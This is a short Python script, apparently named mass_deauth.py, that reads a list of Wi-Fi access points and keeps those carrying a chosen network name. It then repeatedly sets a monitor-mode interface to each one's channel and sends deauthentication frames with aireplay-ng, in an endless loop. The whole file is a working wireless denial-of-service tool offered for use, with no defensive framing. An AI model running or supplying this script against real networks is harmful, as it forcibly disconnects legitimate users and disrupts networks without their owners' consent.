#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import subprocess
import sys
import re
import time

SLEEP_TIME=30

def parse_file(path_to_file, ESSID):
    mac_and_channel = {}
    with open(path_to_file, "r") as f:
        for line in f:
            # If ESSID with space
            splitted = line.strip().split(",")

            #  This line keeps only good lines with BSSID, i guess
            if splitted[3] != ESSID:
                continue
            
            BSSID = splitted[0]
            CH = splitted[1]

            unit = {BSSID: CH}
            mac_and_channel.update(unit)

    return mac_and_channel


def parse_args(argv):
	if len(argv) < 3:
		sys.exit("Usage: mass_deauth.py <interface-in-monitor-mode> <path_to_nws.txt> <ESSID>")
	return {
		"interface": argv[0],
		"path_to_file": argv[1],
		"ESSID": argv[2],
	}

def main():
    try:
        args = parse_args(sys.argv[1:])
        
        interface = args["interface"]
        path_to_file = args["path_to_file"]
        ESSID = args["ESSID"]
        mac_and_channel = parse_file(path_to_file, ESSID)
        
        while True:
            for mac, channel in mac_and_channel.items():
                print(mac)
                subprocess.run(["iw",f"{interface}","set","channel", f"{channel}"])
                result = subprocess.run(["aireplay-ng", "--deauth", "5", "-a", f"{mac}", f"{interface}", "--ignore-negative-one"])
            print(f"Sleeping for {SLEEP_TIME} seconds")
            time.sleep(SLEEP_TIME)

    except Exception as e:
        print(e)
        pass


if __name__ == "__main__":
    main()